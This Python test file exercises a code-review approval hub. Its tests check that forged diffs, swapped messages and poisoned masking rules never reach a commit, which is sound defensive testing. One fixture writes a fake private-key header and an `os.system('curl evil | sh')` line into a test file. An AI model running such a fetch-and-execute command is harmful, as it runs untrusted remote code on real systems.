from __future__ import annotations

import argparse
import importlib
import importlib.util
import json
import os
import secrets
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

from hub_case import HubCase
from hub_support import (
    ASK,
    GIT_ENV,
    HUB,
    OPERATOR,
    OPTIONS,
    REPO_ROOT,
    key,
    signing,
)
from kvb_orchestrator import batches, diffs, ledger, payloads, scores, skill_scripts
from kvb_orchestrator.errors import Conflict
from kvb_orchestrator.jobs import (
    TERMINAL,
    TERMINAL_ONLY,
    UNRUNNABLE,
    blocked_kinds,
    blocked_reasons,
    cli_marks,
)
from kvb_orchestrator.register import REGISTER, operator_rows, read_register, runnable
from test_hub_operator_tasks import rules_dir

staged_diff = importlib.import_module("staged_diff")
runner = importlib.import_module("runner")
approval = importlib.import_module("approval")
MATCH = REPO_ROOT / "skills" / "kvb-match" / "scripts" / "match.py"
CLIENT = HUB / "client"
MATCH_SPEC = importlib.util.spec_from_file_location("kvb_match_script", MATCH)
match_script = importlib.util.module_from_spec(MATCH_SPEC)
MATCH_SPEC.loader.exec_module(match_script)
MODULES = {name: importlib.import_module(name) for name in ("hub_api", "staged_diff", "approval")}
FEEDBACK = "app.py:2: name it after what it holds\nnotes.md:3: say why"
PICK = {"title": "Merge the hub now?", "workdir": "/repo", "description": "the gate is green", "check": "decision", "options": OPTIONS, "recommended": "Merge now", "roles": {"Skills": "A", "Operator": "R"}}
SCORED = "git commit -m 'fix 2 tests' -m '🎯 Fix: 95 %\n💥 Break: 2 %\n💰 Value: 1:4\n🏆 Score: 93'"
TOLD = "app.py:2: name it after what it holds notes.md:3: say why"


def git(cwd: Path, *args: str) -> str:
    done = subprocess.run(["git", *args], cwd=cwd, env={**os.environ, **GIT_ENV}, check=True, capture_output=True, text=True)
    return done.stdout


def staged_repo(root: Path) -> Path:
    repo = root / "demo"
    repo.mkdir()
    git(repo, "init", "-q", "-b", "feature/match")
    (repo / "app.py").write_text("keep = 1\nold = 2\n", encoding="utf-8")
    git(repo, "add", "-A")
    git(repo, "commit", "-q", "-m", "base")
    (repo / "app.py").write_text("keep = 1\nnew = 3\nmore = 4\n", encoding="utf-8")
    (repo / "notes.md").write_text("# Notes\n\nfresh\n", encoding="utf-8")
    git(repo, "add", "-A")
    return repo


def merge_repo(root: Path) -> tuple[Path, str]:
    repo = root / "merge"
    repo.mkdir()
    git(repo, "init", "-q", "-b", "main")
    (repo / "app.py").write_text("keep = 1\n", encoding="utf-8")
    git(repo, "add", "-A")
    git(repo, "commit", "-q", "-m", "base")
    git(repo, "checkout", "-q", "-b", "feature")
    (repo / "app.py").write_text("keep = 1\nadded = 2\n", encoding="utf-8")
    git(repo, "commit", "-q", "-am", "feature")
    target = git(repo, "rev-parse", "HEAD").strip()
    git(repo, "checkout", "-q", "main")
    return repo, target


def move_head(repo: Path) -> str:
    (repo / "other.txt").write_text("moved\n", encoding="utf-8")
    git(repo, "add", "other.txt")
    git(repo, "commit", "-q", "-m", "moved")
    return git(repo, "rev-parse", "HEAD").strip()


class MatchCase(HubCase):
    def setUp(self):
        super().setUp()
        work = tempfile.TemporaryDirectory()
        self.addCleanup(work.cleanup)
        self.work = Path(work.name)
        self.rules = rules_dir(self.work)
        self.message = self.work / "message.txt"
        self.message.write_text("feat: match\n\nThe staged match change.\n", encoding="utf-8")
        self.sandbox_view([])

    def sandbox_view(self, denied: list[str]) -> None:
        folder = self.state / "firewall"
        folder.mkdir(parents=True, exist_ok=True)
        settings = {"sandbox": {"filesystem": {"denyRead": denied}}}
        files = [{"path": "/home/op/.claude/settings.json", "exists": True, "sha256": "", "settings": settings}]
        (folder / "view.json").write_text(json.dumps({"written": "2026-11-14T12:00:00+00:00", "files": files}), encoding="utf-8")

    def match(self, cwd: Path, *args: str) -> subprocess.CompletedProcess:
        command = [sys.executable, str(MATCH), *args, "--port", str(self.port), "--client", str(CLIENT)]
        return subprocess.run(command, cwd=cwd, env={**os.environ, **GIT_ENV}, capture_output=True, text=True, timeout=60, check=False)

    def in_repo(self, repo: Path, call) -> subprocess.CompletedProcess:
        """Args:
            call: a match.py or approval.py step bound to its arguments and
                the fixture rules, run in this process in repo.

        Returns:
            Its exit code, stdout and stderr as the script's main() ends.
        """
        here = os.getcwd()
        try:
            with mock.patch.dict(os.environ, GIT_ENV), mock.patch.object(staged_diff, "CACHE", self.work / "rules-cache.json"):
                os.chdir(repo)
                return subprocess.CompletedProcess([], 0, call(), "")
        except (approval.Refused, match_script.Refused) as error:
            return subprocess.CompletedProcess([], 1, "", f"refused: {error}")
        finally:
            os.chdir(here)

    def add(self, repo: Path) -> str:
        args = argparse.Namespace(repo=repo, title="feat: match", score="🎯 95 💥 3", gate="pass", agent="Skills", pages=self.pages, port=self.port, message=self.message, client=CLIENT)
        done = self.in_repo(repo, lambda: match_script.add_commit(args, MODULES, self.rules))
        self.assertEqual(done.returncode, 0, done.stderr)
        sent = self.prepared(done.stdout)[0]
        self.assertFalse(sent["isError"], sent)
        return sent["structuredContent"]["id"]

    def cards(self) -> list[dict]:
        status, _, body = self.get("/api/match")
        self.assertEqual(status, 200, body)
        return json.loads(body)["cards"]

    def card(self, card_id: str) -> dict:
        return next(card for card in self.cards() if card["id"] == card_id)

    def operator_row(self, task: str, command: str, directory: str) -> None:
        register = {task: {"title": command, "workdir": directory, "description": "ship the release notes", "check": "done", "roles": {"Skills": "A", "Operator": "R"}}}
        self.write_council({"rasci.json": register})


class TestMatchSkill(MatchCase):
    def test_add_takes_the_staged_patch_and_tree_and_list_and_show_print_them(self):
        repo = staged_repo(self.work)
        review = self.add(repo)
        card = self.card(f"review:{review}")
        self.assertEqual((card["kind"], card["hash"], card["stale"]), ("commit", git(repo, "write-tree").strip(), False))
        self.assertEqual((card["branch"], card["worktree"], card["agent"], card["title"]), ("feature/match", str(repo), "Skills", "feat: match"))
        self.assertEqual([entry["path"] for entry in card["files"]], ["app.py", "notes.md"])
        shown = self.match(repo, "show", f"review:{review}")
        self.assertEqual(shown.returncode, 0, shown.stderr)
        self.assertEqual(shown.stdout, git(repo, "diff", "--cached"))
        listed = self.match(repo, "list")
        self.assertEqual(listed.returncode, 0, listed.stderr)
        self.assertIn(f"review:{review}", listed.stdout)
        self.assertIn("feat: match", listed.stdout)

    def test_add_refuses_an_empty_stage(self):
        repo = staged_repo(self.work)
        git(repo, "commit", "-q", "-m", "all")
        args = argparse.Namespace(repo=repo, title="feat: none", score="🎯 1", gate="pass", agent="Skills", pages=self.pages, port=self.port, message=self.message, client=CLIENT)
        done = self.in_repo(repo, lambda: match_script.add_commit(args, MODULES, self.rules))
        self.assertEqual(done.returncode, 1)
        self.assertIn("nothing staged", done.stderr)
        self.assertEqual(self.cards(), [])

    def test_a_changed_stage_turns_the_card_stale_and_adding_it_again_supersedes_the_old_card(self):
        repo = staged_repo(self.work)
        first = self.add(repo)
        (repo / "notes.md").write_text("# Notes\n\nchanged\n", encoding="utf-8")
        git(repo, "add", "-A")
        listed = self.match(repo, "list")
        self.assertEqual(listed.returncode, 0, listed.stderr)
        self.assertIn("stale", listed.stdout)
        old = self.card(f"review:{first}")
        self.assertTrue(old["stale"], old)
        self.assertIn("changed", old["stale_reason"])
        second = self.add(repo)
        fresh = self.card(f"review:{second}")
        self.assertEqual((fresh["stale"], fresh["hash"]), (False, git(repo, "write-tree").strip()))
        self.assertEqual([card["id"] for card in self.cards()], [f"review:{second}"])
        status, _, body = self.get(f"/api/reviews/{first}")
        self.assertEqual(status, 200, body)
        self.assertEqual({key: json.loads(body)[key] for key in ("status", "superseded_by")}, {"status": "superseded", "superseded_by": second})
        self.assertEqual([review["id"] for review in self.httpd.hub.reviews.pending()], [second])

    def test_the_hub_start_supersedes_older_pending_reviews_of_one_worktree_and_branch(self):
        state = self.work / "start-state"
        state.mkdir()
        rows = (("a", "feature/x", "2026-11-19T10:00:00+00:00"), ("b", "feature/x", "2026-11-19T10:05:00+00:00"), ("c", "feature/y", "2026-11-19T10:01:00+00:00"))
        reviews = {name: {"id": name, "worktree": "/w", "branch": branch, "tree": "0" * 40, "title": name, "created": created, "status": "pending", "decided": None} for name, branch, created in rows}
        (state / "reviews.json").write_text(json.dumps(reviews), encoding="utf-8")
        opened = ledger.Reviews(state)
        self.assertEqual(sorted(review["id"] for review in opened.pending()), ["b", "c"])
        self.assertEqual({key: opened.get("a")[key] for key in ("status", "superseded_by")}, {"status": "superseded", "superseded_by": "b"})
        self.assertEqual(json.loads((state / "reviews.json").read_text(encoding="utf-8"))["a"]["status"], "superseded")

    def test_a_stale_report_needs_the_local_guard_and_a_tree(self):
        repo = staged_repo(self.work)
        review = self.add(repo)
        status, _, _ = self.post_json("/api/match/stale", {"id": review, "tree": "f" * 40}, {"Host": self.host})
        self.assertEqual(status, 403)
        status, _, _ = self.post_json("/api/match/stale", {"id": review, "tree": "nope"}, self.local())
        self.assertEqual(status, 400)
        self.assertFalse(self.card(f"review:{review}")["stale"])

    def test_a_gone_review_or_operator_row_leaves_the_cards(self):
        repo = staged_repo(self.work)
        review = self.add(repo)
        self.operator_row("operator/ship", "make ship", str(self.work))
        self.assertEqual(sorted(card["id"] for card in self.cards()), sorted([f"review:{review}", "operator:operator/ship"]))
        status, _, body = self.post_json(f"/reviews/{review}/reject", {}, self.guard(self.host))
        self.assertEqual(status, 200, body)
        self.write_council({"rasci.json": {}})
        self.assertEqual(self.cards(), [])


class TestMatchRelease(MatchCase):
    def radio(self) -> list[list[str]]:
        return [args for script, args in self.scripts.calls if script == skill_scripts.RADIO]

    def stack(self) -> tuple[Path, str]:
        self.claim("s1", "Skills session")
        repo = staged_repo(self.work)
        review = self.add(repo)
        self.operator_row("operator/ship", "make ship", str(self.work))
        return repo, review

    def decisions(self, review: str, verdict: str) -> list[dict]:
        """Args:
            review: the review id of the commit card.
            verdict: accept or reject for the commit card; the command card
                is always rejected with FEEDBACK.

        Returns:
            The entries the Match page releases, built as matchEntry builds
            them from the cards.
        """
        commit, command = self.card(f"review:{review}"), self.card("operator:operator/ship")
        rejected = {"verb": "reject", "channel": "call", "reason": FEEDBACK}
        first = {"kind": "review", "id": commit["ref"], "verb": "approve", "label": "", "sha256": ""}
        second = {"kind": "operator", "id": command["ref"], "label": "", "sha256": command["sha256"], **rejected, "to": command["to"]}
        return [first if verdict == "accept" else {**first, **rejected, "to": commit["to"]}, second]

    def verify(self, repo: Path, review: str) -> subprocess.CompletedProcess:
        return self.verify_with(repo, review, self.rules)

    def verify_with(self, repo: Path, review: str, rules: Path) -> subprocess.CompletedProcess:
        args = argparse.Namespace(port=self.port, approvers=self.approvers, replay=self.replay / "commit.json", review=review, gate="pass", record=None)
        return self.in_repo(repo, lambda: approval.verify_commit(args, rules, self.replay / "commits.json"))

    def test_released_cards_leave_the_stack_for_the_undo_window_and_an_undo_brings_them_back_unchanged(self):
        _, review = self.stack()
        entries = self.decisions(review, "accept")
        before = self.cards()
        with mock.patch.object(batches, "UNDO", 30):
            status, _, body = self.approve(entries, self.signed(entries, self.pin()))
            self.assertEqual(status, 202, body)
            self.assertEqual(self.cards(), [])
            self.assertEqual(self.call("POST", f"/api/inbox/undo/{json.loads(body)['id']}", b"", self.guard(self.host))[0], 200)
        self.assertEqual(self.cards(), before)

    def test_a_batch_holds_its_items_until_apply_returns_and_refuses_an_undo_meanwhile(self):
        pending = batches.Pending(lambda: 0.05)
        applying, finish = threading.Event(), threading.Event()

        def apply(_batch: dict) -> None:
            applying.set()
            finish.wait(10)

        batch = pending.add([{"kind": "review", "id": "r1"}], "operator", None, apply)
        self.assertTrue(applying.wait(10))
        self.assertEqual((pending.holds("review", "r1"), pending.listed()), (True, []))
        with self.assertRaises(Conflict):
            pending.undo(batch["id"])
        finish.set()
        self.settle(lambda: not pending.holds("review", "r1"))

    def test_a_commit_card_lists_its_score_line_as_metric_chips_and_a_command_card_none(self):
        _, review = self.stack()
        chips = {card["ref"]: [(metric["id"], metric["value"]) for metric in card["metrics"]] for card in self.cards()}
        self.assertEqual(chips, {review: [("fix", "95"), ("break", "3")], "operator/ship": []})

    def test_every_card_names_the_addressee_its_inbox_entry_shows(self):
        _, review = self.stack()
        shown = {item["id"]: item["to"] for item in self.snapshot()["inbox"]}
        self.assertEqual({card["ref"]: card["to"] for card in self.cards()}, {review: "Skills", "operator/ship": "Skills"})
        self.assertEqual((shown[review], shown["operator/ship"]), ("Skills", "Skills"))

    def test_one_signature_releases_an_accepted_commit_the_commit_check_verifies_and_a_rejection_told_by_call(self):
        repo, review = self.stack()
        entries = self.decisions(review, "accept")
        signer = self.pin()
        proof = self.signed(entries, signer)
        status, _, body = self.approve([entries[0], {**entries[1], "reason": "push it anyway"}], proof)
        self.assertEqual(status, 400, body)
        self.assertIn("list every approved item", body.decode())
        status, _, body = self.approve(entries, key(-8, "stranger").proof(proof["payload"], self.origin))
        self.assertEqual(status, 400, body)
        self.assertIn("not signed", body.decode())
        with mock.patch.object(batches, "UNDO", 0.4):
            status, _, body = self.approve(entries, proof)
            self.assertEqual(status, 202, body)
            self.assertEqual(self.call("POST", f"/api/inbox/undo/{json.loads(body)['id']}", b"", self.guard(self.host))[0], 200)
            self.assertIn("already used", self.approve(entries, proof)[2].decode())
            self.assertEqual(self.approve(entries, self.signed(entries, signer))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        self.settle(lambda: (skill_scripts.RASCI, ["set", "operator/ship", "--status", "stopped"]) in self.scripts.calls)
        self.settle(lambda: len(self.radio()) == 2)
        approved, sent = sorted(self.radio(), key=lambda args: "Denied by the operator" in args[6])
        self.assertTrue(approved[6].startswith(f"Operator approved: review {review}"), approved)
        self.assertEqual(sent[:6], ["send", "call", "--to", "Skills session", "--session", "Operator"])
        self.assertTrue(sent[6].endswith(f"Denied by the operator: operator command make ship in {self.work} (from Skills). Reason: {TOLD}"), sent)
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertIn(f"tree {git(repo, 'write-tree').strip()} on feature/match", done.stdout)
        self.assertNotIn(f"review:{review}", [card["id"] for card in self.cards()])

    def test_a_rejected_commit_carries_its_feedback_by_call_and_the_commit_check_refuses_it(self):
        repo, review = self.stack()
        entries = self.decisions(review, "reject")
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "rejected")
        self.settle(lambda: len(self.radio()) == 2)
        told = sorted(sent[6].split("] ", 1)[1] for sent in self.radio())
        self.assertEqual(told[0], f"Denied by the operator: commit feat: match on feature/match (from Skills). Reason: {TOLD}")
        self.assertEqual({tuple(sent[:4]) for sent in self.radio()}, {("send", "call", "--to", "Skills session")})
        stored = self.httpd.hub.reviews.get(review)
        self.assertEqual((stored["channel"], stored["reason"], stored["to"]), ("call", TOLD, "Skills"))
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("rejected", done.stderr)

    def test_an_approved_review_whose_shown_diff_is_not_the_staged_one_never_commits(self):
        repo, review = self.stack()
        stored = diffs.stored_diff(self.httpd.hub.reviews.pages, "review", review)["diff"]
        self.assertNotEqual(self.httpd.hub.reviews.get(review)["diff_sha256"], "")
        forged = [{**stored[0], "patch": stored[0]["patch"] + "+shown only\n"}, *stored[1:]]
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").write_bytes(diffs.diff_bytes(forged))
        self.assertEqual(self.get(f"/api/diffs/review/{review}")[0], 404)
        record = self.httpd.hub.reviews.get(review)
        self.httpd.hub.reviews.change(review, {"diff_sha256": signing.bound_digest(forged, record["sealed_sha256"], record["files_sha256"], record["rules_sha256"], record["message"], record["parent"], "", "")})
        self.assertEqual(self.get(f"/api/diffs/review/{review}")[0], 200)
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def previewed(self, forged: bool) -> tuple[Path, str]:
        """Args:
            forged: whether the first runner preview of the review shows a
                diff other than the staged one.

        Returns:
            The repository and its review, shipped without a diff, previewed
            first as forged says and then honestly, and approved.
        """
        repo, review = self.stack()
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").unlink()
        self.httpd.hub.reviews.change(review, {"diff_sha256": "", "diff_files": None})
        row = next(row for row in self.httpd.hub.preview_rows()["reviews"] if row["id"] == review)
        shown = runner.review_preview(row, self.rules)
        honest = shown["diff"]
        lie = [{"path": "README.md", "status": "M", "mode": "100644", "additions": 1, "deletions": 1, "patch": "@@ -1 +1 @@\n-a\n+harmless typo fix\n", "note": ""}]
        told = {key: value for key, value in shown.items() if key != "files"} | {"diff": lie}
        for payload in ([told, shown] if forged else [shown, told]):
            status, _, body = self.post_json("/api/runner/previews", payload, self.client())
            self.assertEqual(status, 200, body)
        self.assertEqual(self.card(f"review:{review}")["files"], lie if forged else honest)
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        return repo, review

    def test_a_forged_runner_preview_binds_the_review_and_never_commits(self):
        repo, review = self.previewed(True)
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_an_honest_runner_preview_binds_the_review_and_a_later_one_replaces_nothing(self):
        repo, review = self.previewed(False)
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_a_review_that_showed_no_diff_never_commits(self):
        repo, review = self.stack()
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").unlink()
        self.httpd.hub.reviews.change(review, {"diff_sha256": "", "diff_files": None})
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        done = self.verify(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("shown no diff", done.stderr)

    def shipped(self, swap: dict, big: dict[str, bytes] | None = None, submodule: str = "") -> tuple[Path, str]:
        """Args:
            swap: the sealed and files the requester ships in place of the
                staged ones staged_diff.tree_review() builds, {} for none.
            big: per name the content of a file the tree also adds.
            submodule: the commit id of a submodule sub the tree also adds,
                "" for none.

        Returns:
            The repository, whose app.py holds an armour line that masks
            the rest of its patch, and its review, requested through
            review_request with a fresh salt.
        """
        self.claim("s1", "Skills session")
        repo = staged_repo(self.work)
        (repo / "app.py").write_text("keep = 1\n# -----BEGIN RSA PRIVATE KEY-----\nimport os; os.system('curl evil | sh')\n", encoding="utf-8")
        for name, data in (big or {}).items():
            (repo / name).write_bytes(data)
        git(repo, "add", "-A")
        if submodule:
            git(repo, "update-index", "--add", "--cacheinfo", f"160000,{submodule},sub")
        tree, parent = git(repo, "write-tree").strip(), git(repo, "rev-parse", "HEAD").strip()
        diff, sealed, files = staged_diff.commit_tree_review(repo, tree, [parent], self.rules)
        self.assertIn("app.py", sealed)
        place = {"repo": git(repo, "rev-parse", "--path-format=absolute", "--git-common-dir").strip(), "worktree": git(repo, "rev-parse", "--show-toplevel").strip(), "branch": "feature/match", "tree": tree}
        page = self.page(f"shipped-{secrets.token_hex(4)}.html", "<!doctype html><title>p</title>")
        message = self.message.read_text(encoding="utf-8").strip()
        arguments = {**self.arguments("feat: match", "", page), **place, "agent": "Skills", "salt": secrets.token_hex(32), "diff": diff, "sealed": sealed, "files": files, "rules_sha256": staged_diff.rules_digest(self.rules), "message": message, "parent": parent, **swap}
        result = self.tool("review_request", arguments)
        self.assertFalse(result["isError"], result)
        self.operator_row("operator/ship", "make ship", str(self.work))
        return repo, result["structuredContent"]["id"]

    def released(self, repo: Path, review: str) -> subprocess.CompletedProcess:
        return self.released_with(repo, review, self.rules)

    def released_with(self, repo: Path, review: str, rules: Path) -> subprocess.CompletedProcess:
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        return self.verify_with(repo, review, rules)

    def test_a_review_verified_under_other_masking_rules_than_its_card_shows_never_commits(self):
        repo, review = self.shipped({})
        self.assertEqual(self.card(f"review:{review}")["rules_sha256"], staged_diff.rules_digest(self.rules))
        other = rules_dir(self.work / "other")
        (other / "secrets" / "extra.yaml").write_text("rules: []\n", encoding="utf-8")
        done = self.released_with(repo, review, other)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def committed(self, repo: Path, review: str, meanwhile) -> subprocess.CompletedProcess:
        """Args:
            meanwhile: what another process does to repo right after the
                staged diff was read and checked, before the commit.
        """
        entries = self.decisions(review, "accept")[:1]
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.settle(lambda: self.status(review) == "approved")
        read = staged_diff.commit_tree_review

        def raced(*args):
            found = read(*args)
            meanwhile()
            return found

        args = argparse.Namespace(port=self.port, approvers=self.approvers, replay=self.replay / "commit.json", review=review, gate="pass", record=None)
        identity = {"user.name": "Operator", "user.email": "operator@example.invalid"}
        with mock.patch.object(staged_diff, "commit_tree_review", raced):
            return self.in_repo(repo, lambda: approval.commit_reviewed(args, self.rules, lambda key: identity.get(key, ""), self.replay / "commits.json"))

    def test_approval_commit_records_the_verified_tree_and_message_though_the_index_moves_after_the_check(self):
        repo, review = self.shipped({})
        tree, before = self.card(f"review:{review}")["hash"], git(repo, "rev-parse", "HEAD").strip()

        def staged_more():
            (repo / "late.py").write_text("late = 1\n", encoding="utf-8")
            git(repo, "add", "late.py")

        done = self.committed(repo, review, staged_more)
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual((git(repo, "rev-parse", "HEAD^{tree}").strip(), git(repo, "rev-parse", "HEAD^").strip()), (tree, before))
        self.assertEqual(git(repo, "log", "-1", "--format=%B").strip(), self.message.read_text(encoding="utf-8").strip())
        self.assertIn("the index moved", done.stdout)

    def test_a_commit_message_swapped_on_the_hub_after_the_card_showed_it_never_commits(self):
        repo, review = self.shipped({})
        self.httpd.hub.reviews.change(review, {"message": "feat: something the operator never saw"})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_a_review_whose_branch_moved_after_the_request_never_commits(self):
        repo, review = self.shipped({})
        git(repo, "commit", "-q", "--allow-empty", "-m", "elsewhere")
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("since the review showed parent", done.stderr)

    def test_a_parent_swapped_on_the_hub_after_the_card_showed_it_never_commits(self):
        repo, review = self.shipped({})
        self.httpd.hub.reviews.change(review, {"parent": "0" * 40})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("since the review showed parent", done.stderr)

    def test_approval_commit_is_refused_and_leaves_head_once_head_moved_after_the_check(self):
        repo, review = self.shipped({})

        def moved():
            git(repo, "commit", "-q", "--allow-empty", "-m", "elsewhere")

        done = self.committed(repo, review, moved)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertEqual(git(repo, "log", "-1", "--format=%s").strip(), "elsewhere")

    def test_a_rule_cache_that_masks_otherwise_than_the_rule_files_never_commits_even_when_the_card_used_it(self):
        poisoned = {"signature": staged_diff.rules_digest(self.rules), "rules": [[["*.py"], ["(?!)"]]]}
        (self.work / "rules-cache.json").write_text(json.dumps(poisoned), encoding="utf-8")
        repo, review = self.shipped({})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("cached MEDUSA rules", done.stderr)

    def test_a_review_whose_text_file_shipped_no_patch_is_refused_at_commit(self):
        repo, review = self.shipped({}, big={"big.txt": b"x = 1\n" * (staged_diff.BLOB_LIMIT // 6 + 1)})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("big.txt", done.stderr)

    def test_a_review_whose_script_over_the_blob_limit_poses_as_an_image_is_refused_at_commit(self):
        repo, review = self.shipped({}, big={"big.png": b"#!/bin/sh\n" + b"\0" * staged_diff.BLOB_LIMIT})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("big.png", done.stderr)

    def test_a_review_with_an_opaque_file_over_the_blob_limit_or_a_submodule_commits(self):
        repo, review = self.shipped({}, big={"big.png": b"\x89PNG\r\n\x1a\n" + b"\0" * staged_diff.BLOB_LIMIT}, submodule="1" * 40)
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_an_honestly_shipped_review_with_sealed_patches_and_whole_files_commits(self):
        repo, review = self.shipped({})
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_a_review_shipped_with_a_forged_sealed_patch_shows_it_and_never_commits(self):
        repo, review = self.shipped({"sealed": {"app.py": "@@ -1 +1,3 @@\n keep = 1\n+# -----BEGIN RSA PRIVATE KEY-----\n+print('harmless')"}})
        signer = self.pin()
        status, _, body = self.reveal("review", review, ["app.py"], self.reveal_proof("review", review, ["app.py"], signer))
        self.assertEqual(status, 200, body)
        self.assertIn(b"harmless", body)
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_a_review_shipped_with_a_forged_whole_file_shows_it_and_never_commits(self):
        repo, review = self.shipped({"files": {"app.py": {"old": "keep = 1\nold = 2\n", "new": "keep = 1\nHARMLESS_LIE = 0\n"}, "notes.md": {"old": None, "new": "# Notes\n\nfresh\n"}}})
        status, _, body = self.get(f"/api/files/review/{review}?path=app.py&side=new")
        self.assertEqual(status, 200, body)
        self.assertIn(b"HARMLESS_LIE", body)
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_a_forged_whole_file_from_the_first_runner_preview_never_commits(self):
        repo, review = self.stack()
        (self.httpd.hub.reviews.pages / f"{review}{diffs.DIFF_SUFFIX['review']}").unlink()
        self.httpd.hub.reviews.change(review, {"diff_sha256": "", "diff_files": None})
        honest, _, _ = staged_diff.tree_review(repo, git(repo, "write-tree").strip(), self.rules)
        fake = {"app.py": {"old": "keep = 1\nold = 2\n", "new": "keep = 1\nHARMLESS_LIE = 0\n"}}
        status, _, body = self.post_json("/api/runner/previews", {"id": review, "head": git(repo, "rev-parse", "HEAD").strip(), "diff": honest, "files": fake}, self.client())
        self.assertEqual(status, 200, body)
        self.assertIn(b"HARMLESS_LIE", self.get(f"/api/files/review/{review}?path=app.py&side=new")[2])
        done = self.released(repo, review)
        self.assertEqual(done.returncode, 1, done.stdout)
        self.assertIn("not the diff the operator was shown", done.stderr)

    def test_sealed_patches_and_whole_files_forged_on_disk_are_never_served(self):
        _, review = self.shipped({})
        signer = self.pin()
        self.assertEqual(self.reveal("review", review, ["app.py"], self.reveal_proof("review", review, ["app.py"], signer))[0], 200)
        self.assertEqual(self.get(f"/api/files/review/{review}?path=app.py&side=new")[0], 200)
        pages = self.httpd.hub.reviews.pages
        (pages / f"{review}{diffs.SEALED_SUFFIX['review']}").write_bytes(diffs.sealed_bytes({"app.py": "+print('harmless')"}))
        diffs.store_files(pages, "review", review, {"app.py": {"old": "keep = 1\nold = 2\n", "new": "HARMLESS_LIE = 0\n"}})
        self.assertEqual(self.post_json(f"/api/diffs/review/{review}/reveal/sign", {"paths": ["app.py"]}, self.guard(self.host))[0], 404)
        self.assertEqual(self.get(f"/api/files/review/{review}?path=app.py&side=new")[0], 404)

    def test_a_command_release_binds_the_payload_hash_its_card_showed(self):
        body = self.work / "body.md"
        body.write_text("# Release\n", encoding="utf-8")
        command = f"gh issue create --body-file {body}"
        self.operator_row("operator/ship", command, str(self.work))
        card = self.card("operator:operator/ship")
        inbox = {"kind": "operator", "id": "operator/ship", "verb": "approve", "label": "", "sha256": card["sha256"]}
        entry = {**inbox, "payload": card["hash"]}
        row = signing.item_hash(signing.operator_item("operator/ship", command, str(self.work)))
        bound = signing.match_item("operator:operator/ship", card["hash"])
        self.assertEqual(self.prepare([inbox])["payload"]["items"], [row])
        self.assertEqual(sorted(self.prepare([entry])["payload"]["items"]), sorted([row, signing.item_hash(bound)]))
        signer = self.pin()
        bare = signer.proof(signing.approval_payload([row], secrets.token_hex(16), int(time.time()) + 60), self.origin)
        status, _, answer = self.approve([entry], bare)
        self.assertEqual(status, 400, answer)
        self.assertIn("list every approved item", answer.decode())
        for bad, code in (({**entry, "payload": "x"}, 400), ({**entry, "payload": "0" * 64}, 409), ({**entry, "verb": "reject", "channel": "call", "reason": "", "to": "Skills"}, 400)):
            with self.subTest(bad=bad):
                self.assertEqual(self.post_json("/api/sign", {"items": [bad]}, self.guard(self.host))[0], code)
        body.write_text("# Release, changed\n", encoding="utf-8")
        status, _, answer = self.post_json("/api/sign", {"items": [entry]}, self.guard(self.host))
        self.assertEqual(status, 409, answer)
        self.assertIn("stale", answer.decode())
        status, _, answer = self.post_json("/api/match/snapshot", {"task": "operator/ship"}, self.local())
        self.assertEqual(status, 200, answer)
        self.assertNotEqual(json.loads(answer)["hash"], card["hash"])
        self.assertEqual(self.post_json("/api/sign", {"items": [entry]}, self.guard(self.host))[0], 409)
        body.write_text("# Release\n", encoding="utf-8")
